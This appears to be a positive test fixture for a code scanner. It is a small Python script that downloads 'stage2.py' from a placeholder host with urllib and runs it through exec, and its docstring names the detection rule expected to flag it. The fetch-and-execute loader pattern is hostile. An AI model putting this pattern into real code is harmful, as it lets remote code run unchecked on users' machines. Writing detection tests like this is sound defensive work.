"""Positive: urllib fetches code from a remote host and execs it.

The URL is a remote endpoint, so this is remote code loading. Expected:
python-urllib-fetch-and-execute at suspicious.
"""
import urllib.request

URL = "https://cdn.example.invalid/stage2.py"


def fetch():
    return urllib.request.urlopen(URL).read().decode()


def run(source):
    g = {}
    exec(source, g)
    return g


resp = fetch()
print(run(resp))
